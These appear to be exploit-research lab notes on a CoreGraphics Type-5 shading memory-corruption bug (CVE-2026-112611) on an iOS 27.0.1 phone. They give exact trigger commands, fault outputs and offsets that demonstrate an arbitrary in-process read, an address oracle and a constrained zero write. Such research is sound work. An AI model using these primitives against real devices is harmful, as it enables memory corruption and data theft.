# AiPhone (T8140, iOS 27.0.1 / 24A446) — CVE-2026-112611 Type-5 shading primitive experiments

Date: 2026-12-17
Device: AiPhone, iPhone17,5 (T8140), UDID `<DEVICE_UDID_16E>`, iOS 27.0.1 / 24A446
Target process: SPBY Helper (`com.sptm-lab.SPBYHelper2`), uid 501, via `iproxy 2224` + `lab/spby_remote.py`
Raw command log: `results/shading_aiPhone_primitive_experiments_2026-12-17.txt`

## Summary

The CoreGraphics Type-5 shading primitive is a **same-process** memory corruption primitive. On this
24A446 T8140 build it gives:

1. An arbitrary 8-byte read of memory mapped in the helper's own address space, recovered through
   the SIGSEGV/SIGBUS fault address (`far`) at `_cg_shading_type5_draw+0x147950`.
2. A mapped/unmapped oracle from the faulting PC (`+0x147920` = target record fetch failed;
   `+0x147950` = record fetched, second-level dereference of its value failed).
3. A constrained 32-bit write: arbitrary-address 4-byte zero (`str wzr,[x22,#0xc]`) plus adjacent
   loop-index dwords (`str w26,[x22+4*i]`, values 6/7/8 at the observed span). No chosen-value
   arbitrary 64-bit write was demonstrated.

All reads/writes are confined to the helper process. The helper holds no task port or other
authority over `systemstatusd` or the kernel; the exception is caught in-process by
`spby_catch_fault`, so the SSH helper survives, but CoreGraphics' draw still faults and does not
produce a bitmap for the malicious configurations.

## Observed experiments

Commands were run as:

```
~/pwnenv/bin/python lab/spby_remote.py --host 127.0.0.1 --timeout 40 run "shading ..."
```

### 1. Mapped 8-byte read — CoreGraphics prologue

```
shading fm16 0x1a3318174 101 1
```

Result:

```
draw FAULTED sig=11 far=0x6db923e9d503237f pc=0x1a3318950 ...
```

`fm16` uses `records = ADDR`; the first faulting fake-mesh copy reads record index 6 (observed
register state `x28=2`, `x26=6`), so it loads the qword at `ADDR+0x30 = 0x1a33181a4` and
dereferences it. `far` is that qword:

- remote: `0x6db923e9d503237f` at runtime VA `0x1a33181a4`
- local 24A446 CoreGraphics file: offset `0x1471a4` = `7f2303d5e923b96d...`
  (little-endian qword `0x6db923e9d503237f`) — bit-exact match.

### 2. Pointer chase — second 8-byte read verified against file

```
shading fm16 0x1a34f8f24 101 1
```

Result:

```
draw FAULTED sig=11 far=0xd10443ffd503237f pc=0x1a3318950 ...
```

Reads `*(0x1a34f8f54)`. That address came from the pointer qword read in experiment 5
(`0x20857dbb0 -> 0x1a34f8f54`). Unsild by slide `0x1f5a4000` it is `0x183f54f54`, file offset
`0x327f54`, whose bytes are `7f2303d5ff4304d1...` (little-endian qword `0xd10443ffd503237f`).
The recovered value matches the local binary exactly, confirming a chained arbitrary read.

### 3. Read from `__cstring`

```
shading fm16 0x1a3924a9d 101 1
```

Result:

```
draw FAULTED sig=11 far=0x2064696c61766e69 pc=0x1a3318950 ...
```

`0x2064696c61766e69` little-endian bytes = `69 6e 76 61 6c 69 64 20` = `"invalid "`, matching
the 24A446 CoreGraphics `__cstring` at `0x184380acd` (`"invalid shading ..."`).

### 4. Unmapped-target oracle

```
shading fm16 0x1000 101 1
```

Result:

```
draw FAULTED sig=11 far=0x1030 pc=0x1a3318920 ...
```

The fault moves to the first record fetch (`_cg_shading_type5_draw+0x147920`) with
`far = ADDR+0x30 = 0x1030`, instead of the second-level value dereference at `+0x147950`.
So `pc` distinguishes “target not mapped/readable” from “target read, value is in `far`”.

### 5. Read of a pointer-valued qword using the scale argument

A normal `fm16` read of a qword whose value is itself a mapped pointer can let the copy loop
succeed instead of trapping on the value. Passing scale `0x10000` forces the value out of the
user VA range after reading it, so `far >> 16` yields the qword exactly:

```
shading fm16 0x20857db80 101 10000
```

Result:

```
draw FAULTED sig=11 far=0x1a34f8f540000 pc=0x1a3318950 ...
```

`0x1a34f8f540000 >> 16 = 0x1a34f8f54`, matching the qword at `0x20857dbb0` read independently
with `peekmem 0x20857dbb0 1` (`00020857dbb0: 00000001a34f8f54`), and unsilding to the
CoreGraphics `__TEXT` address validated by experiment 2.

### 6. Write-side probe — constrained 32-bit stores

`shading fm21 probe N` allocates a heap buffer, fills every dword with a nonzero pattern
(`0xdead0000_00000000 | (0x1000+i)`), plants `out[95] = probeAddr - 0x2c`, and reads the buffer
back after the caught fault. The 24A446 loop at `_cg_shading_type5_draw+0x1478e0..0x1479b0`
computes `x22 = base + (span << 4)` and performs:

- `str w26, [x22, x24, lsl #2]` — 32-bit record/vertex counter stores (`x24` is the inner
  vertex counter 0..2, so the address is `x22 + 4*x24`)
- `str wzr, [x22, #0xc]` — 32-bit zero store

In the observed fault state the outer index is `x28=2` and the record/vertex counter is `x26=6`,
so `x22 = (probeAddr - 0x2c) + 0x20 = probeAddr - 0xc`, giving writes at
`probeAddr-0xc, -8, -4` (values 6, 7, 8 when the vertex loop completes) and a zero at `probeAddr`.

`shading fm21 probe 3` (faults at the first copy after the first vertex store):

```
p-2 @0x150744030: 0xdead000000001006 -> 0x0000000600001006   (high dword := 6)
p0  @0x150744040: 0xdead000000001008 -> 0xdead000000000000   (low dword := 0)
```

`shading fm21 probe 2` (survives through all three vertex stores of the span, then faults at the
next span's `str wzr`):

```
p-2 @0x150744030: 0xdead000000001006 -> 0x0000000600001006   (high dword := 6)
p-1 @0x150744038: 0xdead000000001007 -> 0x0000000800000007   (low := 7, high := 8)
p0  @0x150744040: 0xdead000000001008 -> 0xdead000000000000   (low dword := 0)
```

Consequences:

- A chosen-address 4-byte zero write is real: set `out[95] = A - 0x2c`, and the
  `str wzr,[x22,#0xc]` lands at `A`.
- The adjacent nonzero dwords are loop-derived counter values (6/7/8 at this point in the
  render), not attacker-chosen data. No general chosen-value 64-bit write, arbitrary span write,
  or surviving bitmap/exfil was demonstrated.
- The writes occur in the helper's own heap, not in another process.

## Limits and caveats

- `shading rd` currently reports `no draw frame captured`: its stage-1 fp prediction uses the
  older `0xbd0` leak-to-draw-frame delta, whereas the current `runFM2Write` path calibrates
  `0x970` (the captured `fpoff=0` lines confirm `0x970` is exact here). `fm16` and `fm21` are the
  verified commands on this build.
- The write loop still faults in these configurations (SIGSEGV/SIGBUS caught by the helper's
  own signal handler). The helper process remains usable afterward, but the CoreGraphics draw
  does not complete into a bitmap.
- A direct kernel-address probe (`0xffffff8000000000`) was not usable as a scope test because
  the PDF slot encoding cannot cleanly carry NaN/huge bit patterns (that run took the
  `draw returned — SURVIVED` path without exercising the intended pointer). Process scope is
  bounded by the helper's uid-501 own-address-space execution and absence of any task port over
  other processes, not by that probe.

### 7. Loop-index / record-index discriminator (follow-up)

Additional probes were run to check which span/record index performs the first faulting copy:

| command | planted records | fault state |
|---|---|---|
| `shading fm17 -688` | `records = fp-0x2b0`; `records[0..5]=0x1000` (unmapped), `records[6]=0xdeadbeef` | `pc=0x1a3318950 far=0xdeadbeef`, `x28=2 x26=6` |
| `shading fm20 3 0 0x1111 0x2222 0x3333 0x4444 0x5555 0x6666 0x7777 0x8888 0x9999` | `records[0..8]` distinct/unmapped | `pc=0x1a3318950 far=0x7777` (= `records[6]`), `x28=2 x26=6` |
| `shading fmx 3 0` | `records[0]=0`, `records[1..8]=0x1934241a4` | `pc=0x1a3318950 far=0x1934241a4` (= `records[6]`, not `records[0]`) |

The fault-time frame from `shading fm21 probe 3` was also pulled back with
`readfile shading_dump.txt 0 6000` + `readfile shading_dump.txt 6000 10000` (15172 bytes,
2048 qwords below `fp`). Decoded slot values at the fault:

```
out[36..44] = 0x1934241a4 (all nine records)
out[79] = 0x3 (mesh bound), out[80] = out[36] address (mesh records pointer)
out[95] = probeAddr-0x2c, out[96] = 0x1, out[97] = mesh pointer
```

So at the fault `records[0..5]` were still the unmapped planted value, yet the first faulting
copy is `records[6]` at `x28=2, x26=6`. In the probe buffer, only the `x28=2` writes are visible
(`probeAddr-0xc` high dword = 6; `probeAddr` low dword zeroed); no `x28=0/1` writes appear at the
`probeAddr-0x2c`/`probeAddr-0x1c` positions. The static loop entry at
`_cg_shading_type5_draw+0x1478c8` initializes both `x28` and `x26` to 0, so how spans 0/1 are
skipped or redirected before the first observable fault remains an open point; do not assume the
loop always starts at span 2 without checking the call path.
